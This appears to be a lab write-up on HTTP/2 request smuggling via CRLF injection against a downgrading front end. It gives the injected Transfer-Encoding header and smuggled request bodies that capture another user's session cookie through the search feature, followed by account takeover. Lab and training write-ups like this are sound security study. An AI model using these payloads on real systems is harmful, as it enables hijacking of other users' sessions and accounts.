<h1>HTTP/2 request smuggling via CRLF injection - FOR EDUCATIONAL PURPOSES ONLY</h1>

In HTTP/1, you can sometimes exploit discrepancies between how servers handle standalone newline (\n) characters to smuggle prohibited headers. If the back-end treats this as a delimiter, but the front-end server does not,
some front-end servers will fail to detect the second header at all.

```Foo: bar\nTransfer-Encoding: chunked```

This discrepancy doesn't exist with the handling of a full CRLF (\r\n) sequence because all HTTP/1 servers agree that this terminates the header.

On the other hand, as HTTP/2 messages are binary rather than text-based, the boundaries of each header are based on explicit, predetermined offsets rather than delimiter characters. This means that \r\n no longer has any
special significance within a header value and, therefore, can be included inside the value itself without causing the header to be split:

```foo: bar\r\nTransfer-Encoding: chunked```

This may seem relatively harmless on its own, but when this is rewritten as an HTTP/1 request, the \r\n will once again be interpreted as a header delimiter. As a result, an HTTP/1 back-end server would see 
two distinct headers:

```
Foo: bar
Transfer-Encoding: chunked
```

<h2>Scenario</h2>

The lab environment has an HTTP/2 front-end that downgrades HTTP/2 requests to HTTP/1.1 before forwarding the request to the HTTP/1.1 back-end. We must smuggle a request that allows us to capture another user's request and
then access their account. We can use the search mechanism as a gadget to store captured requests.

1. CRLF Inject a Transfer-Encoding header into another header. If we achieve Differential Responses then we have confirmed H2.TE via CRLF Injection. To add a header, ensure you're request is HTTP/2 and go to the
"Request Headers" section and add a header

<img width="1847" height="681" alt="image" src="https://github.com/user-attachments/assets/b090be56-58e6-43a8-87e6-63618595f66f" />


[HTTP/2 REQUEST BODY - FULL HTTP/2 REQUEST BECOMES KETTLED AND CANNOT BE REPRESENTED IN HTTP/1.1 SYNTAX]

```
0

GET /fakepath69420 HTTP/1.1
Host: 0a02008a0416750e83d72907006000d2.web-security-academy.net
Content-Type: application/x-www-form-urlencoded
Content-Length: 15

x=1

```

[REQUEST 1]

```
HTTP/2 200 OK
Content-Type: text/html; charset=utf-8
Set-Cookie: session=redacted; Secure; HttpOnly; SameSite=None
Set-Cookie: _lab_analytics=redacted; Secure; HttpOnly; SameSite=None
X-Frame-Options: SAMEORIGIN
Content-Length: 8902
```

[REQUEST 2]

```
HTTP/2 404 Not Found
Content-Type: application/json; charset=utf-8
Set-Cookie: session=redacted; Secure; HttpOnly; SameSite=None
Set-Cookie: _lab_analytics=redacted; Secure; HttpOnly; SameSite=None
X-Frame-Options: SAMEORIGIN
Content-Length: 11

"Not Found"
```

<mark>H2.TE Via CRLF Injection Confirmed</mark>

2. Now that we have confirmed H2.TE Via CRLF Injection In HTTP/2 headers, we can capture another user's request using the search mechanism as a text storing gadget. Send the following request, wait about 10 seconds and then
request the / page (web root)

[HTTP/2 REQUEST BODY]

```
0

POST / HTTP/1.1
Host: 0a02008a0416750e83d72907006000d2.web-security-academy.net
Cookie: session=l7NhTk6d2n22LZLfxrTW9dqpktXcNmNb
Content-Type: application/x-www-form-urlencoded
Content-Length: 850

search=x
```

[EVENTUALLY WE CAPTURE THE VICTIM USER'S REQUEST AND SESSION COOKIE]

<img width="992" height="321" alt="image" src="https://github.com/user-attachments/assets/3f32a0e9-b10b-4220-ab42-ef9994639524" />

3. We can then use the Victim's session cookie to view their /my-account page

<img width="1410" height="686" alt="image" src="https://github.com/user-attachments/assets/7c9f4906-82d6-4960-b4e8-0e1cdf35d4cc" />


